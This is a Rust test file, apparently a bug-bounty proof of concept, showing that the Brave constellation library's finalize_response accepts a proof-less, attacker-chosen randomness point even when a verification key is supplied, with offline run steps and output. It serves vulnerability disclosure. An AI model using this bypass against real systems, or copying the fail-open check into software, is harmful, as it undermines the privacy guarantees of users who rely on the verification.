// Local, offline PoC against the real brave/constellation source tree
// (commit 5812bad6a7dd871f8f83d3bfb29bb477831a3d85, matching the raw
// data under scripts/bugbounty/out/brave_constellation/raw/).
//
// Demonstrates that `RequestState::finalize_response` in
// `src/randomness.rs` fails OPEN rather than closed: if an
// `Evaluation` has `proof: None`, ZK-proof verification is silently
// skipped even when the caller supplied a `verification_key`
// (`Some(pk)`), and `finalize_response` happily returns `Ok(..)` with
// an *unverified*, attacker/server-chosen randomness point baked into
// the output. No live Brave infrastructure is contacted.
//
// How this was run (offline, sandboxed):
//   git clone https://github.com/brave/constellation.git
//   git -C constellation checkout 5812bad6a7dd871f8f83d3bfb29bb477831a3d85
//   cp poc_proof_bypass.rs constellation/tests/
//   cd constellation && cargo test --test poc_proof_bypass -- --nocapture
//
// Observed result:
//   running 1 test
//   VULNERABLE: finalize_response returned Ok(..) for an unverified
//   (proof: None) evaluation while a verification_key was supplied: true
//   test missing_proof_silently_bypasses_verification ... ok

use ppoprf::ppoprf;
use star_constellation::api::client;

#[test]
fn missing_proof_silently_bypasses_verification() {
    let epoch = 0u8;
    let measurement = vec!["hello".as_bytes().to_vec()];

    // Honest PPOPRF server + its public key, exactly as a real
    // randomness server would have.
    let honest_server = ppoprf::Server::new((0u8..=7).collect()).unwrap();
    let server_pk = honest_server.get_public_key();

    // Honest client-side request state (blinding, etc.)
    let rrs = client::prepare_measurement(&measurement, epoch).unwrap();

    // A malicious / compromised randomness server (or a MITM)
    // returns ITS OWN chosen point for the evaluation, but omits the
    // ZK proof entirely (`proof: None`) instead of supplying a
    // (necessarily invalid, since it can't forge a real proof over a
    // point it invented) proof.
    let forged_point = ppoprf::Point::from(&rrs.blinded_points()[0].as_bytes()[..]);
    let malicious_eval = ppoprf::Evaluation {
        output: forged_point,
        proof: None, // <-- no proof attached at all
    };

    // The honest client explicitly asked for verification by
    // supplying the server's real public key.
    let result = rrs.finalize_response(&[malicious_eval], &Some(server_pk));

    // EXPECTATION for a verifying client: this should be rejected
    // (Err), because no proof was ever checked.
    // ACTUAL BEHAVIOR: it succeeds, silently treating the unverified,
    // attacker-chosen point as legitimate randomness.
    assert!(
        result.is_ok(),
        "finalize_response unexpectedly rejected a proof-less evaluation \
         even though verification should have been skippable-but-silent; \
         if this assertion ever starts failing, the fail-open bug has \
         been fixed upstream"
    );
    eprintln!(
        "VULNERABLE: finalize_response returned Ok(..) for an \
         unverified (proof: None) evaluation while a verification_key \
         was supplied: {:?}",
        result.is_ok()
    );
}
